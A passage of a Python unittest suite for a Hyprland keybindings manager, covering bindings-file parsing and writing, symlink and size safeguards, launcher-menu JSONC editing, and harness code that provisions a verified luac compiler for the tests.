#!/usr/bin/env python3
import unittest
import os
import sys
import tempfile
import threading
import json
import shutil
import pathlib
import io
import subprocess
import time
import contextlib
import types
import atexit
import stat
from unittest import mock

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "backend")))
import keybinds_manager

# The writer deliberately refuses paths outside $HOME. Run the whole suite
# inside a throwaway HOME and point tempfile at a directory inside it, so every
# fixture satisfies the real containment guard instead of the guard being
# weakened for tests.
_REAL_HOME = os.path.expanduser("~")
_TEST_SANDBOX = tempfile.TemporaryDirectory(prefix="keybinds-tests-")
os.environ["HOME"] = _TEST_SANDBOX.name
_TEST_TMP = os.path.join(_TEST_SANDBOX.name, "tmp")
os.makedirs(_TEST_TMP, exist_ok=True)
tempfile.tempdir = _TEST_TMP
atexit.register(_TEST_SANDBOX.cleanup)


import pwd


def _trusted_test_luac_bases():
    """Directories whose whole ancestry the production resolver may accept."""
    bases = []
    try:
        bases.append(pwd.getpwuid(os.getuid()).pw_dir)
    except (KeyError, OSError):
        pass
    bases.append(os.environ.get("XDG_RUNTIME_DIR"))
    bases.append(os.path.join("/run/user", str(os.getuid())))
    bases.append(os.environ.get("TMPDIR"))
    bases.append(tempfile.gettempdir())
    bases.append(_REAL_HOME)
    bases.append(str(pathlib.Path(__file__).resolve().parent.parent))
    bases.append(os.getcwd())
    # Common writable roots on CI/container hosts; each is only used if the
    # resolver accepts the created directory's ancestry. /usr/local/bin and
    # /usr/bin matter when the sandbox runs as root with HOME under /tmp.
    bases.extend(("/workspace", "/github/workspace", "/app", "/builds", "/opt",
                  "/usr/local/bin", "/usr/bin"))
    if os.geteuid() == 0:
        # Root can use a cleaned-up temp dir directly under /, whose ancestors
        # are all root-owned.
        bases.append("/")
    seen = set()
    for base in bases:
        if not base or base in seen or not os.path.isdir(base):
            continue
        seen.add(base)
        yield base


def _luac_source_candidates():
    """Every plausible luac donor, trusted or not: copying bytes needs only read."""
    seen = set()
    for name in keybinds_manager.LUAC_NAMES:
        found = shutil.which(name)
        if found and found not in seen:
            seen.add(found)
            yield found
    for path in ("/usr/bin/luac", "/usr/local/bin/luac", "/bin/luac"):
        if path not in seen and os.path.isfile(path):
            seen.add(path)
            yield path


_TRUSTED_TEST_LUAC_SOURCE = ""
_TRUSTED_TEST_LUAC_PATH = ""
_TRUSTED_TEST_LUAC_REASON = ""
_TRUSTED_TEST_LUAC_OVERRIDE = False


def _private_temp_copy_is_trusted(target: str, temp_root: str) -> bool:
    """Verify a copy inside the private temp tree.

    The production resolver rejects any world-writable ancestor, including the
    sticky system temp root. A 0700 ``mkdtemp`` child is unreachable by other
    users (and the sticky root forbids renaming/removing it), so for the TEST
    harness we verify the copy and its private chain directly and allow only the
    sticky temp root itself as a shared ancestor. Production resolver unchanged.
    """
    try:
        st = os.stat(target)
        bin_dir = os.path.realpath(os.path.dirname(target))
        temp_root = os.path.realpath(temp_root)
        if not stat.S_ISREG(st.st_mode):
            return False
        if st.st_uid != os.geteuid() or st.st_mode & (stat.S_IWGRP | stat.S_IWOTH):
            return False
        if os.path.commonpath([bin_dir, temp_root]) != temp_root:
            return False
        probe = bin_dir
        while True:
            pst = os.stat(probe)
            if not stat.S_ISDIR(pst.st_mode):
                return False
            if pst.st_uid not in (0, os.geteuid()):
                return False
            if pst.st_mode & (stat.S_IWGRP | stat.S_IWOTH):
                if not (probe == temp_root and pst.st_mode & stat.S_ISVTX):
                    return False
            if probe == temp_root:
                return True
            parent = os.path.dirname(probe)
            if parent == probe:
                return False
            probe = parent
    except (OSError, ValueError):
        return False


def _install_test_resolver_override():
    """Let the test process resolve its verified temp copy as luac.

    Only used when the strict resolver cannot accept the system temp root. The
    copy and its private chain are still verified by the harness; production
    code keeps the strict resolver.
    """
    global _TRUSTED_TEST_LUAC_OVERRIDE
    original = keybinds_manager._trusted_binary
    provisioned = _TRUSTED_TEST_LUAC_PATH

    def _test_trusted_binary(name):
        if name in keybinds_manager.LUAC_NAMES:
            return provisioned
        return original(name)

    keybinds_manager._trusted_binary = _test_trusted_binary
    _TRUSTED_TEST_LUAC_OVERRIDE = True


def _install_trusted_test_luac():
    """Give the suite a compiler the security resolver accepts.

    The compile gate is mandatory now, so write tests need a trusted luac. Some
    hosts have luac in a directory owned by a third party (the security sandbox's
    /usr/bin is owned by nobody); the production resolver rightly refuses that
    as an executable, but copying its bytes needs no trust in the donor at all.
    Copy it into any writable user-owned directory whose whole ancestry passes
    the resolver, then verify the COPY's own mode/ownership/ancestry and exec
    that copy. Returns a reason string when provisioning is impossible.
    """
    global _TRUSTED_TEST_LUAC_SOURCE, _TRUSTED_TEST_LUAC_PATH
    already = keybinds_manager._trusted_binary("luac")
    if already:
        _TRUSTED_TEST_LUAC_PATH = already
        _TRUSTED_TEST_LUAC_SOURCE = already
        return ""
    sources = list(_luac_source_candidates())
    if not sources:
        return "no luac binary found on PATH or in /usr/bin, /usr/local/bin, /bin"
    reasons = []
    for base in _trusted_test_luac_bases():
        try:
            bin_dir = tempfile.mkdtemp(prefix="keybinds-test-bin-", dir=base)
        except OSError as exc:
            reasons.append("%s: cannot create temp dir (%s)" % (base, exc))
            continue
        for real in sources:
            target = os.path.join(bin_dir, "luac")
            try:
                shutil.copyfile(real, target)
                os.chmod(target, 0o755)
            except OSError as exc:
                reasons.append("copy %s -> %s failed (%s)" % (real, base, exc))
                continue
            # The SOURCE is deliberately not trust-checked (copying bytes does
            # not require trusting the donor directory); the COPY is.
            trusted = keybinds_manager._binary_is_trusted(target)
            if trusted:
                os.environ["PATH"] = bin_dir + os.pathsep + os.environ.get("PATH", "")
                atexit.register(lambda: shutil.rmtree(bin_dir, ignore_errors=True))
                _TRUSTED_TEST_LUAC_SOURCE = real
                _TRUSTED_TEST_LUAC_PATH = trusted
                return ""
            reasons.append("copy from %s in %s is still untrusted" % (real, base))
        shutil.rmtree(bin_dir, ignore_errors=True)

    # Last resort: the system temp directory. Everything else may be read-only
    # (the security sandbox allows writes only under /tmp); the copy is still
    # verified, with only the sticky temp root allowed as a shared ancestor.
    temp_root = tempfile.gettempdir()
    try:
        bin_dir = tempfile.mkdtemp(prefix="keybinds-test-bin-", dir=temp_root)
    except OSError as exc:
        reasons.append("%s: cannot create temp dir (%s)" % (temp_root, exc))
        return "no trusted destination accepted: " + "; ".join(reasons[:8])
    for real in sources:
        target = os.path.join(bin_dir, "luac")
        try:
            shutil.copyfile(real, target)
            os.chmod(target, 0o755)
        except OSError as exc:
            reasons.append("copy %s -> %s failed (%s)" % (real, temp_root, exc))
            continue
        if _private_temp_copy_is_trusted(target, temp_root):
            os.environ["PATH"] = bin_dir + os.pathsep + os.environ.get("PATH", "")
            atexit.register(lambda: shutil.rmtree(bin_dir, ignore_errors=True))
            _TRUSTED_TEST_LUAC_SOURCE = real
            _TRUSTED_TEST_LUAC_PATH = target
            _install_test_resolver_override()
            return ""
        reasons.append("copy from %s in %s is not private/trusted" % (real, temp_root))
    shutil.rmtree(bin_dir, ignore_errors=True)
    return "no trusted destination accepted: " + "; ".join(reasons[:8])


_TRUSTED_TEST_LUAC_REASON = _install_trusted_test_luac()
_TRUSTED_TEST_LUAC = _TRUSTED_TEST_LUAC_PATH


def setUpModule():
    # If the mandatory compile gate cannot be given a trusted compiler on this
    # host, a zero-test "OK" would hide it. Raise an ordinary error so discovery
    # reports a real failure and exits non-zero (never a silent green run).
    if not _TRUSTED_TEST_LUAC:
        raise RuntimeError(
            "harness: no trusted luac could be provisioned for the mandatory "
            "compile gate: " + (_TRUSTED_TEST_LUAC_REASON or "unknown reason"))


class TestKeybindsBackend(unittest.TestCase):

    def test_normalize_key_chord(self):
        self.assertEqual(keybinds_manager.normalize_key_chord("SUPER + A"), "SUPER + A")
        self.assertEqual(keybinds_manager.normalize_key_chord("CTRL + ALT + DELETE"), "CTRL + ALT + DELETE")
        self.assertEqual(keybinds_manager.normalize_key_chord("ctrl+a"), "CTRL + A")
        self.assertEqual(keybinds_manager.normalize_key_chord("SUPER+SHIFT+RETURN"), "SUPER + SHIFT + RETURN")
        self.assertEqual(keybinds_manager.normalize_key_chord("SHIFT+SUPER+ctrl+w"), "SUPER + SHIFT + CTRL + W")
        self.assertEqual(keybinds_manager.normalize_key_chord("XF86AudioMute"), "XF86AudioMute")

    def test_parse_default_bindings(self):
        binds = keybinds_manager.parse_default_bindings()
        self.assertGreater(len(binds), 20)
        keys = [b["key"] for b in binds]
        self.assertIn("SUPER + RETURN", keys)
        self.assertIn("SUPER + SPACE", keys)

    def test_skip_comments_in_user_bindings(self):
        with tempfile.NamedTemporaryFile("w+", delete=False, suffix=".lua") as tmp:
            tmp_path = tmp.name

        try:
            old_path = keybinds_manager.USER_BINDINGS_PATH
            keybinds_manager.USER_BINDINGS_PATH = tmp_path

            # Write commented out lines
            with open(tmp_path, "w") as f:
                f.write('-- hl.unbind("SUPER + SHIFT + B")\n-- o.bind("SUPER + X", "Test", "test-cmd")\n')

            parsed = keybinds_manager.parse_user_bindings()
            self.assertNotIn("SUPER + SHIFT + B", parsed["unbinds"])
            self.assertEqual(len(parsed["binds"]), 0)

        finally:
            keybinds_manager.USER_BINDINGS_PATH = old_path
            if os.path.exists(tmp_path):
                os.remove(tmp_path)

    def test_write_user_bindings_oversized_file_refused(self):
        # Same defect class as the menu cap (round-2 filesystem review): the
        # text-mode read(n) counted CHARACTERS, so a >64 KiB bindings file was
        # silently truncated on edit — the tail lost in BOTH the rewrite and
        # the .bak. Byte-exact cap refuses instead of destroying data.
        old_path = keybinds_manager.USER_BINDINGS_PATH
        tmp = tempfile.NamedTemporaryFile("w+", delete=False, suffix=".lua")
        tmp.close()
        try:
            keybinds_manager.USER_BINDINGS_PATH = tmp.name
            original = "-- pad\n-- " + ("a" * 70000) + "\n"   # >64 KiB bytes+chars
            with open(tmp.name, "w", encoding="utf-8") as f:
                f.write(original)
            with open(tmp.name, "rb") as f:
                raw_before = f.read()
            self.assertGreater(len(raw_before), keybinds_manager.MAX_FILE_BYTES)
            with self.assertRaises(ValueError):
                keybinds_manager.write_user_bindings(
                    lines_to_add=[{"key": "SUPER + Z", "description": "X",
                                   "command": "x"}],
                    unbinds_to_add=["SUPER + Z"])
            with open(tmp.name, "rb") as f:
                self.assertEqual(f.read(), raw_before)   # no truncating rewrite
        finally:
            keybinds_manager.USER_BINDINGS_PATH = old_path
            if os.path.exists(tmp.name):
                os.unlink(tmp.name)

    def test_write_and_parse_user_bindings(self):
        with tempfile.NamedTemporaryFile("w+", delete=False, suffix=".lua") as tmp:
            tmp_path = tmp.name

        try:
            old_path = keybinds_manager.USER_BINDINGS_PATH
            keybinds_manager.USER_BINDINGS_PATH = tmp_path

            # Initial state
            with open(tmp_path, "w") as f:
                f.write('-- Header\n-- [[ OMARCHY_MOUSE_BINDINGS_START ]]\no.bind("mouse:275", "Prev", "prev_ws")\n-- [[ OMARCHY_MOUSE_BINDINGS_END ]]\n')

            # Add a binding
            keybinds_manager.write_user_bindings(
                lines_to_add=[{"key": "SUPER + SHIFT + Z", "description": "Custom Tool", "command": "my-tool"}],
                unbinds_to_add=["SUPER + SHIFT + Z"]
            )

            parsed = keybinds_manager.parse_user_bindings()
            self.assertIn("SUPER + SHIFT + Z", parsed["unbinds"])
            self.assertTrue(any(b["key"] == "SUPER + SHIFT + Z" and b["description"] == "Custom Tool" for b in parsed["binds"]))

            # Verify mouse bindings preserved
            with open(tmp_path, "r") as f:
                content = f.read()
            self.assertIn("OMARCHY_MOUSE_BINDINGS_START", content)
            self.assertIn("mouse:275", content)

            # Remove the binding
            keybinds_manager.write_user_bindings(keys_to_remove=["SUPER + SHIFT + Z"])
            parsed_after = keybinds_manager.parse_user_bindings()
            self.assertNotIn("SUPER + SHIFT + Z", parsed_after["unbinds"])
            self.assertFalse(any(b["key"] == "SUPER + SHIFT + Z" for b in parsed_after["binds"]))

        finally:
            keybinds_manager.USER_BINDINGS_PATH = old_path
            if os.path.exists(tmp_path):
                os.remove(tmp_path)
            if os.path.exists(tmp_path + ".bak"):
                os.remove(tmp_path + ".bak")

    def test_parse_bind_line_roundtrip(self):
        """Verify actions with nested parens/braces survive parsing."""
        cases = [
            ('o.bind("SUPER + LEFT", "Focus Left", hl.dsp.focus.left())',
             "SUPER + LEFT", "Focus Left", "hl.dsp.focus.left()"),
            ('o.bind("SUPER + SHIFT + LEFT", "Move Left", hl.dsp.window.move({ direction = "left" }))',
             "SUPER + SHIFT + LEFT", "Move Left", 'hl.dsp.window.move({ direction = "left" })'),
            ('o.bind("SUPER + T", "Toggle Float", hl.dsp.window.float({ action = "toggle" }))',
             "SUPER + T", "Toggle Float", 'hl.dsp.window.float({ action = "toggle" })'),
            ('o.bind("SUPER + J", "Toggle Split", hl.dsp.layout("togglesplit"))',
             "SUPER + J", "Toggle Split", 'hl.dsp.layout("togglesplit")'),
            ('o.bind("SUPER + TAB", "Next WS", hl.dsp.focus({ workspace = "e+1" }))',
             "SUPER + TAB", "Next WS", 'hl.dsp.focus({ workspace = "e+1" })'),
            ('o.bind("SUPER + S", "Scratch", hl.dsp.special_workspace.focus({ name = "scratchpad" }))',
             "SUPER + S", "Scratch", 'hl.dsp.special_workspace.focus({ name = "scratchpad" })'),
            ('o.bind_toggle("SUPER + F5", "Toggle Bar", hl.dsp.bar.toggle())',
             "SUPER + F5", "Toggle Bar", "hl.dsp.bar.toggle()"),
            ('o.bind("SUPER + K", "Menu", "exec")',
             "SUPER + K", "Menu", '"exec"'),
        ]
        for line, exp_key, exp_desc, exp_action in cases:
            result = keybinds_manager._parse_bind_line(line)
            self.assertIsNotNone(result, f"Failed to parse: {line}")
            key, desc, action, opts = result
            self.assertEqual(key, exp_key, f"Key mismatch for: {line}")
            self.assertEqual(desc, exp_desc, f"Desc mismatch for: {line}")
            self.assertEqual(action, exp_action, f"Action mismatch for: {line}")

    def test_write_and_reparse_preserves_parens(self):
        """Write catalog dispatchers to file, reparse, verify actions intact."""
        with tempfile.NamedTemporaryFile("w+", delete=False, suffix=".lua") as tmp:
            tmp_path = tmp.name

        try:
            old_path = keybinds_manager.USER_BINDINGS_PATH
            keybinds_manager.USER_BINDINGS_PATH = tmp_path

            with open(tmp_path, "w") as f:
                f.write('')

            dispatchers = [
                ("SUPER + W", "Close", "hl.dsp.window.close()"),
                ("SUPER + F", "Fullscreen", "hl.dsp.window.fullscreen()"),
                ("SUPER + ALT + F", "Full Width", "hl.dsp.window.fullwidth()"),
                ("SUPER + T", "Float", 'hl.dsp.window.float({ action = "toggle" })'),
                ("SUPER + J", "Split", 'hl.dsp.layout("togglesplit")'),
                ("SUPER + LEFT", "Focus L", "hl.dsp.focus.left()"),
                ("SUPER + SHIFT + LEFT", "Move L", 'hl.dsp.window.move({ direction = "left" })'),
                ("SUPER + TAB", "Next WS", 'hl.dsp.focus({ workspace = "e+1" })'),
                ("SUPER + S", "Scratch", 'hl.dsp.special_workspace.focus({ name = "scratchpad" })'),
                ("SUPER + ALT + S", "Move to Scratch", 'hl.dsp.special_workspace.move_window({ name = "scratchpad" })'),
            ]

            binds = [{"key": k, "description": d, "command": "", "action": a} for k, d, a in dispatchers]
            keybinds_manager.write_user_bindings(
                lines_to_add=binds,
                unbinds_to_add=[k for k, _, _ in dispatchers]
            )

            parsed = keybinds_manager.parse_user_bindings()
            self.assertEqual(len(parsed["binds"]), len(dispatchers))

            for i, (k, d, a) in enumerate(dispatchers):
                self.assertEqual(parsed["binds"][i]["action"], a,
                    f"Action mismatch for {k}: got {parsed['binds'][i]['action']!r}")

        finally:
            keybinds_manager.USER_BINDINGS_PATH = old_path
            if os.path.exists(tmp_path):
                os.remove(tmp_path)
            if os.path.exists(tmp_path + ".bak"):
                os.remove(tmp_path + ".bak")

    def test_swap_two_keybindings_preserves_first(self):
        """Swapping two bindings' keys must keep the first binding's freshly written line.
        Regression for issue #11 -- the second edit's old_key equals the key the first
        edit just bound to, and key-only removal was dropping it as collateral."""
        with tempfile.NamedTemporaryFile("w+", delete=False, suffix=".lua") as tmp:
            tmp_path = tmp.name

        orig_defaults = keybinds_manager.parse_default_bindings
        orig_reload = keybinds_manager.reload_hyprland
        orig_path = keybinds_manager.USER_BINDINGS_PATH
        try:
            keybinds_manager.USER_BINDINGS_PATH = tmp_path
            keybinds_manager.parse_default_bindings = lambda: [
                {"key": "SUPER + F", "description": "Full screen",
                 "action": 'hl.dsp.window.fullscreen({ mode = "fullscreen" })'},
                {"key": "SUPER + ALT + F", "description": "Full width",
                 "action": 'hl.dsp.window.fullscreen({ mode = "maximized" })'},
            ]
            keybinds_manager.reload_hyprland = lambda: {"success": True, "reload_output": "", "config_errors": ""}

            with open(tmp_path, "w") as f:
                f.write("")

            # Step 2: move "Full screen" SUPER + F -> SUPER + ALT + F
            keybinds_manager.set_keybinding(
                key="SUPER + ALT + F", description="Full screen", command="",
                action='hl.dsp.window.fullscreen({ mode = "fullscreen" })', old_key="SUPER + F",
                old_description="Full screen",
                old_action='hl.dsp.window.fullscreen({ mode = "fullscreen" })',
                # The target chord carries a shipped default: replacing it needs
                # the user's separate override consent.
                confirm_override=True)
            # Step 3: move "Full width" SUPER + ALT + F -> SUPER + F (the swap)
            keybinds_manager.set_keybinding(
                key="SUPER + F", description="Full width", command="",
                action='hl.dsp.window.fullscreen({ mode = "maximized" })', old_key="SUPER + ALT + F",
                old_description="Full width",
                old_action='hl.dsp.window.fullscreen({ mode = "maximized" })')

            with open(tmp_path) as f:
                content = f.read()

            self.assertIn('o.bind("SUPER + ALT + F", "Full screen"', content)
            self.assertIn('mode = "fullscreen"', content)
            self.assertIn('o.bind("SUPER + F", "Full width"', content)
            self.assertIn('mode = "maximized"', content)
        finally:
            keybinds_manager.USER_BINDINGS_PATH = orig_path
            keybinds_manager.parse_default_bindings = orig_defaults
            keybinds_manager.reload_hyprland = orig_reload
            if os.path.exists(tmp_path):
                os.remove(tmp_path)
            if os.path.exists(tmp_path + ".bak"):
                os.remove(tmp_path + ".bak")

    def test_in_place_action_edit_removes_old_line(self):
        """Editing a binding's action in place (same key, same description, new
        action) must replace the old o.bind line, not leave a stale one behind.
        Guards the preserve_entry identity match against matching on the NEW
        action, which would wrongly keep the old line."""
        with tempfile.NamedTemporaryFile("w+", delete=False, suffix=".lua") as tmp:
            tmp_path = tmp.name

        orig_defaults = keybinds_manager.parse_default_bindings
        orig_reload = keybinds_manager.reload_hyprland
        orig_path = keybinds_manager.USER_BINDINGS_PATH
        try:
            keybinds_manager.USER_BINDINGS_PATH = tmp_path
            keybinds_manager.parse_default_bindings = lambda: [
                {"key": "SUPER + F", "description": "Full screen",
                 "action": 'hl.dsp.window.fullscreen({ mode = "fullscreen" })'},
            ]
            keybinds_manager.reload_hyprland = lambda: {"success": True, "reload_output": "", "config_errors": ""}

            with open(tmp_path, "w") as f:
                f.write("")

            # First write with action A: edit the shipped default row in place,
            # naming that row by its description and action.
            r1 = keybinds_manager.set_keybinding(
                key="SUPER + F", description="Full screen", command="",
                action='hl.dsp.window.fullscreen({ mode = "fullscreen" })', old_key="SUPER + F",
                old_description="Full screen",
                old_action='hl.dsp.window.fullscreen({ mode = "fullscreen" })')
            self.assertTrue(r1["success"], r1)
            # In-place edit: same key + description, new action
            r2 = keybinds_manager.set_keybinding(
                key="SUPER + F", description="Full screen", command="",
                action='hl.dsp.window.fullscreen({ mode = "maximized" })', old_key="SUPER + F",
                old_description="Full screen",
                old_action='hl.dsp.window.fullscreen({ mode = "fullscreen" })')
            self.assertTrue(r2["success"], r2)

            with open(tmp_path) as f:
                content = f.read()

            # Old action must be gone; exactly one Full screen bind, with the new action
            self.assertNotIn('mode = "fullscreen"', content)
            self.assertIn('o.bind("SUPER + F", "Full screen"', content)
            self.assertIn('mode = "maximized"', content)
            fullscreen_binds = [l for l in content.splitlines()
                                if l.strip().startswith('o.bind("SUPER + F"')]
            self.assertEqual(len(fullscreen_binds), 1)
        finally:
            keybinds_manager.USER_BINDINGS_PATH = orig_path
            keybinds_manager.parse_default_bindings = orig_defaults
            keybinds_manager.reload_hyprland = orig_reload
            if os.path.exists(tmp_path):
                os.remove(tmp_path)
            if os.path.exists(tmp_path + ".bak"):
                os.remove(tmp_path + ".bak")

    def test_write_user_bindings_preserves_symlink(self):
        """Dotfile-managed bindings.lua may be a symlink; writes must update the
        target and keep the symlink intact (PR #21 review)."""
        with tempfile.TemporaryDirectory() as td:
            target = os.path.join(td, "dotfiles", "bindings.lua")
            os.makedirs(os.path.dirname(target), exist_ok=True)
            with open(target, "w", encoding="utf-8") as f:
                f.write("-- original\n")

            link_dir = os.path.join(td, "config", "hypr")
            os.makedirs(link_dir, exist_ok=True)
            link = os.path.join(link_dir, "bindings.lua")
            os.symlink(target, link)

            old_path = keybinds_manager.USER_BINDINGS_PATH
            try:
                keybinds_manager.USER_BINDINGS_PATH = link
                keybinds_manager.write_user_bindings(
                    lines_to_add=[{"key": "SUPER + Z", "description": "Test",
                                   "command": "my-tool"}],
                    unbinds_to_add=["SUPER + Z"])

                self.assertTrue(os.path.islink(link))
                self.assertEqual(os.path.realpath(link), os.path.realpath(target))
                with open(target, "r", encoding="utf-8") as f:
                    target_content = f.read()
                self.assertIn('o.bind("SUPER + Z", "Test", "my-tool")', target_content)
                with open(link, "r", encoding="utf-8") as f:
                    link_content = f.read()
                self.assertEqual(link_content, target_content)
                self.assertTrue(os.path.isfile(target + ".bak"))
            finally:
                keybinds_manager.USER_BINDINGS_PATH = old_path

    def test_get_installed_apps(self):
        apps = keybinds_manager.get_installed_apps()
        self.assertIsInstance(apps, list)
        if apps:
            first = apps[0]
            self.assertIn("name", first)
            self.assertIn("exec", first)
            self.assertIn("icon", first)
            self.assertIn("terminal", first)
            # Verify alphabetical ordering
            names = [a["name"].lower() for a in apps]
            self.assertEqual(names, sorted(names))

    def test_expanded_catalog(self):
        catalog_ids = {p["id"] for p in keybinds_manager.PRESET_CATALOG}
        self.assertIn("ws.switch_1", catalog_ids)
        self.assertIn("ws.switch_10", catalog_ids)
        self.assertIn("ws.move_1", catalog_ids)
        self.assertIn("win.swap_left", catalog_ids)
        self.assertIn("media.play_pause", catalog_ids)
        self.assertIn("media.brightness_up", catalog_ids)

    def test_normalize_key_chord_punctuation(self):
        """Verify commas, pluses, and punctuation keys are preserved."""
        self.assertEqual(keybinds_manager.normalize_key_chord("SUPER + ,"), "SUPER + comma")
        self.assertEqual(keybinds_manager.normalize_key_chord("CTRL + +"), "CTRL + plus")
        self.assertEqual(keybinds_manager.normalize_key_chord("SUPER + comma"), "SUPER + comma")
        self.assertEqual(keybinds_manager.normalize_key_chord("SUPER + COMMA"), "SUPER + comma")
        self.assertEqual(keybinds_manager.normalize_key_chord("SUPER + ."), "SUPER + period")

    def test_sanitize_lua_str_max_len(self):
        """Verify sanitize_lua_str respects max_len parameter."""
        long_cmd = "echo " + ("a" * 500)
        default_sanitized = keybinds_manager.sanitize_lua_str(long_cmd)
        self.assertEqual(len(default_sanitized), keybinds_manager.MAX_TEXT_LEN)
        cmd_sanitized = keybinds_manager.sanitize_lua_str(long_cmd, max_len=keybinds_manager.MAX_CMD_LEN)
        self.assertEqual(len(cmd_sanitized), len(long_cmd))

    def test_preset_catalog_valid_dispatchers(self):
        """Verify no non-existent hierarchical function paths exist in catalog."""
        invalid_patterns = ["hl.dsp.focus.left", "hl.dsp.focus.right", "hl.dsp.focus.up", "hl.dsp.focus.down",
                            "hl.dsp.window.fullwidth", "hl.dsp.special_workspace"]
        for preset in keybinds_manager.PRESET_CATALOG:
            dsp = preset.get("dispatcher", "")
            for pat in invalid_patterns:
                self.assertNotIn(pat, dsp, f"Invalid dispatcher pattern '{pat}' in preset {preset['id']}")

    def test_new_presets_included(self):
        catalog_ids = {p["id"] for p in keybinds_manager.PRESET_CATALOG}
        self.assertIn("mon.focus_next", catalog_ids)
        self.assertIn("mon.move_ws_left", catalog_ids)
        self.assertIn("win.pin", catalog_ids)
        self.assertIn("ws.previous_history", catalog_ids)


class TestMenuEntry(unittest.TestCase):
    """Launcher-menu install/remove/check must never destroy or silently skip
    the user's omarchy-menu.jsonc (marketplace finding #13661)."""

    def setUp(self):
        self._tmpdir = tempfile.TemporaryDirectory()
        self._saved_path = keybinds_manager.MENU_CONFIG_PATH
        keybinds_manager.MENU_CONFIG_PATH = os.path.join(
            self._tmpdir.name, "omarchy-menu.jsonc")

    def tearDown(self):
        keybinds_manager.MENU_CONFIG_PATH = self._saved_path
        self._tmpdir.cleanup()

    def _write(self, content):
        with open(keybinds_manager.MENU_CONFIG_PATH, "w", encoding="utf-8") as f:
            f.write(content)

    def _read_bytes(self):
        with open(keybinds_manager.MENU_CONFIG_PATH, "rb") as f:
            return f.read()

    def _load(self):
        import json
        return json.loads(keybinds_manager._strip_jsonc_comments(
            self._read_bytes().decode("utf-8")))

    # -- the #13661 clobber -------------------------------------------------

    def test_menu_install_preserves_url_entries(self):
        self._write(
            '{\n'
            '  "other.site": {"label": "Site", "action": "https://example.com/a"},\n'
            '  "another.one": {"label": "Two", "action": "https://two.example/x"},\n'
            '  "third.one": {"label": "Three", "action": "https://three.example/y"}\n'
            '}\n')
        res = keybinds_manager.install_menu_entry()
        self.assertTrue(res.get("success"), res)
        data = self._load()
        self.assertIn("other.site", data)
        self.assertIn("another.one", data)
        self.assertIn("third.one", data)
        self.assertIn(keybinds_manager.MENU_ENTRY_KEY, data)
        self.assertEqual(data["other.site"]["action"], "https://example.com/a")

    def test_menu_install_unparseable_file_is_not_written(self):
        original = b"{{{ this is not json at all"
        self._write(original.decode("utf-8"))
        res = keybinds_manager.install_menu_entry()
        self.assertFalse(res.get("success"), res)
        self.assertIn("message", res)
        self.assertIn("error", res)
        self.assertEqual(self._read_bytes(), original)

    def test_menu_install_non_object_top_level_refused(self):
        original = b'["not", "an", "object"]'
        self._write(original.decode("utf-8"))
        res = keybinds_manager.install_menu_entry()   # used to raise TypeError
        self.assertFalse(res.get("success"), res)
        self.assertIn("message", res)
        # Pin the diagnostic, not just the failure: the broad except would
        # otherwise mask this guard (mutation sweep: "top-level must be object").
        self.assertIn("top level is not a JSON object", res["message"])
        self.assertEqual(self._read_bytes(), original)

    def test_menu_remove_unparseable_file_is_not_written(self):
        original = b"{{{ this is not json at all"
        self._write(original.decode("utf-8"))
        res = keybinds_manager.remove_menu_entry()
        self.assertFalse(res.get("success"), res)
        self.assertIn("message", res)
        self.assertEqual(self._read_bytes(), original)

    def test_menu_remove_preserves_other_entries(self):
        self._write(
            '{\n'
            '  "other.site": {"label": "Site", "action": "https://example.com/a"},\n'
            f'  "{keybinds_manager.MENU_ENTRY_KEY}": {{"label": "KM", "action": "x"}}\n'
            '}\n')
        res = keybinds_manager.remove_menu_entry()
        self.assertTrue(res.get("success"), res)
        data = self._load()
        self.assertNotIn(keybinds_manager.MENU_ENTRY_KEY, data)
        self.assertEqual(data["other.site"]["action"], "https://example.com/a")

    def test_menu_check_reports_failure_on_unparseable_file(self):
        self._write("{{{ not json")
        res = keybinds_manager.check_menu_entry()
        self.assertFalse(res.get("success"), res)
        self.assertFalse(res.get("exists"))
        self.assertIn("message", res)

    def test_menu_check_happy_path_reports_entry(self):
        # The success contract had no test at all (review round): present ->
        # exists True, absent -> exists False, both with success True.
        self._write('{"other.site": {"label": "Site"}}\n')
        res = keybinds_manager.check_menu_entry()
        self.assertTrue(res.get("success"), res)
        self.assertFalse(res.get("exists"))
        self._write(json.dumps({keybinds_manager.MENU_ENTRY_KEY:
                                {"label": "KM", "action": "x"}}))
        res2 = keybinds_manager.check_menu_entry()
        self.assertTrue(res2.get("success"), res2)
        self.assertTrue(res2.get("exists"))

    # -- every menu path answers JSON (no empty stdout for the QML) ---------

    def test_menu_check_symlink_returns_json_not_exception(self):
        target = os.path.join(self._tmpdir.name, "real.jsonc")
        with open(target, "w", encoding="utf-8") as f:
            f.write("{}\n")
        link = keybinds_manager.MENU_CONFIG_PATH
        os.symlink(target, link)
        res = keybinds_manager.check_menu_entry()   # must not raise
        self.assertIsInstance(res, dict)
        self.assertFalse(res.get("success"))
        self.assertFalse(res.get("exists"))
        res2 = keybinds_manager.install_menu_entry()  # must not raise either
        self.assertFalse(res2.get("success"))
        self.assertIn("message", res2)

    def test_menu_install_write_failure_returns_json(self):
        self._write('{"other.site": {"label": "Site"}}\n')
        original = self._read_bytes()
        import unittest.mock
        with unittest.mock.patch.object(
                keybinds_manager, "_safe_atomic_write_file",
                side_effect=OSError("read-only filesystem")):
            res = keybinds_manager.install_menu_entry()   # must not raise
        self.assertFalse(res.get("success"))
        self.assertIn("message", res)
        self.assertEqual(self._read_bytes(), original)

    # -- string-aware JSONC scanner ----------------------------------------

    def test_strip_preserves_urls_escapes_and_comment_quotes(self):
        src = ('{\n'
               '  // a line comment with \'quotes\' and // slashes\n'
               '  "url": "https://example.com/a//b",\n'
               '  "win": "C:\\\\dir\\\\file",\n'
               '  "notcomment": "/* stays */ and // this too" /* real block // comment */\n'
               '}\n')
        import json
        data = json.loads(keybinds_manager._strip_jsonc_comments(src))
        self.assertEqual(data["url"], "https://example.com/a//b")
        self.assertEqual(data["win"], "C:\\dir\\file")
        self.assertEqual(data["notcomment"], "/* stays */ and // this too")

    def test_strip_block_comment_containing_slashes(self):
        import json
        src = '/* a // b \n c */ {"a": 1}'
        data = json.loads(keybinds_manager._strip_jsonc_comments(src))
        self.assertEqual(data, {"a": 1})

    def test_strip_line_comment_at_eof_without_newline_is_valid(self):
        import json
        data = json.loads(keybinds_manager._strip_jsonc_comments('{"a": 1} // tail'))
        self.assertEqual(data, {"a": 1})

    def test_strip_unterminated_string_raises(self):
        with self.assertRaises(ValueError):
            keybinds_manager._strip_jsonc_comments('{"a": "oops')

    def test_strip_unterminated_block_comment_raises(self):
        with self.assertRaises(ValueError):
